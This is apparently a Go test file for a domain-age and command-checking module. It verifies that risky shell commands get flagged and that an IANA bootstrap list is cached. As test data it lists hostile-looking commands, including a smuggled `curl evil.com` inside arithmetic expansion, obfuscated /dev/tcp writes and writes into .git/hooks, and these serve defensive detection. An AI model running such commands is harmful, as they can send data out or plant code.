package domainage

import (
	"context"
	"net/http"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// The silent set shrank: each of these can run a command or write somewhere that runs one.
func TestExtractDomainsFromCommand_should_Ask_When_TheCommandCanRunOrPlantCode(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`git rebase -x ./x main`, `git rebase --exec ./x main`, `git rebase main`, `git merge topic`, `git worktree add x`,
		`git restore f`, `git tag v1`, `git log --output=.git/hooks/x`, `git diff -o x`, `git diff --output x`,
		`sed -n 1p f`, `sed -i s/a/b/ f`, `sed '1e id' f`, `sed --expression=1e f`, `sed -e1e f`, `sed 'w out' f`,
		`x='a[$(curl evil.com)]'; echo $((x))`, `[[ $x -eq 1 ]]`, `(( n++ ))`, `for ((i=0;i<3;i++)); do echo $i; done`, `echo $((y+1))`,
		`d=dev; echo x > /$d/tcp/h/80`, `p=/de; q=v; echo x > $p$q/tcp/h/80`, `echo x > ${a}${b}/tcp/h/80`, `echo x > $'\x2fdev/tcp/h/80'`,
		`echo x > /${d}/log`,
		`echo x > .GIT/hooks/pre-commit`, `cp x .Git/config`, `cd .git && ls`, `cd ../.git/hooks`, `echo x > $d/.git/hooks/x`, `cp x $d.git/x`,
		`sort -o .git/hooks/x f`, `sort f`, `find . -fprint .git/hooks/x`, `find . -name x`, `uniq in .git/hooks/x`, `uniq f`,
		`export $x=1`, `export ${x}=1`, `export $n=a`,
	} {
		assert.Contains(t, ExtractDomainsFromCommand(command), Unverified, command)
	}
}

func TestExtractDomainsFromCommand_should_StaySilent_When_OnlyPlainLocalCommandsRun(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`echo x > $OUT`, `echo x > ${LOG}`, `echo x >> $TMPDIR/x.log`, `ls 2> "$ERRS"`,
		`echo $((1+2))`, `(( 3 > 2 ))`, `[[ -f x ]]`, `[[ 1 -eq 1 ]]`,
		`git stash`, `git rev-parse HEAD`, `git status`, `git log --oneline`, `git diff HEAD~1`,
		`cp a b`, `mv a b`, `jq . f`, `sleep 1`, `chmod +x f`, `export CI=1`,
	} {
		assert.Empty(t, ExtractDomainsFromCommand(command), command)
	}
}

// The IANA list of served TLDs is fetched outside the lookup slot, remembered for a day,
// and a failure to read it is remembered for the short window only.
func TestIsNewlyRegistered_should_ReadTheBootstrapListAgain_When_ItsDayHasPassed(t *testing.T) {
	t.Parallel()
	var calls, bootstrapCalls atomic.Int32
	d := bootstrapChecker("xyz", &calls, &bootstrapCalls)
	now := time.Now()
	d.now = func() time.Time { return now }

	_, err := d.IsNewlyRegistered(context.Background(), "a.ru")
	require.Error(t, err)
	now = now.Add(23 * time.Hour)
	_, _ = d.IsNewlyRegistered(context.Background(), "b.su")
	assert.EqualValues(t, 1, bootstrapCalls.Load(), "within a day the list is reused")
	now = now.Add(2 * time.Hour)
	_, _ = d.IsNewlyRegistered(context.Background(), "c.cn")
	assert.EqualValues(t, 2, bootstrapCalls.Load(), "after a day it is read again")
}

func TestIsNewlyRegistered_should_NotReadTheBootstrapForEveryDomain_When_IANAIsDown(t *testing.T) {
	t.Parallel()
	var bootstrapCalls atomic.Int32
	d := NewDomainAgeChecker(true)
	d.SetTransport(rdapFunc(func(r *http.Request) (*http.Response, error) {
		if strings.Contains(r.URL.Host, "iana.org") {
			bootstrapCalls.Add(1)
			return status(500)
		}
		return status(404)
	}))
	now := time.Now()
	d.now = func() time.Time { return now }
	for _, host := range []string{"a.ru", "b.ru", "c.ru", "d.ru"} {
		_, err := d.IsNewlyRegistered(context.Background(), host)
		require.Error(t, err)
	}
	assert.EqualValues(t, 1, bootstrapCalls.Load())
	now = now.Add(61 * time.Second)
	_, _ = d.IsNewlyRegistered(context.Background(), "e.ru")
	assert.EqualValues(t, 2, bootstrapCalls.Load(), "tried again after the short window")
}

func TestIsNewlyRegistered_should_GiveUp_When_TheCallerCancelsDuringTheBootstrap(t *testing.T) {
	t.Parallel()
	ctx, cancel := context.WithCancel(context.Background())
	d := NewDomainAgeChecker(true)
	d.SetTransport(rdapFunc(func(r *http.Request) (*http.Response, error) {
		if strings.Contains(r.URL.Host, "iana.org") {
			cancel()
			<-r.Context().Done()
			return nil, r.Context().Err()
		}
		return status(404)
	}))
	done := make(chan error, 1)
	go func() { _, err := d.IsNewlyRegistered(ctx, "slow.ru"); done <- err }()
	select {
	case err := <-done:
		assert.Error(t, err)
	case <-time.After(5 * time.Second):
		t.Fatal("the lookup did not honour its context")
	}
}
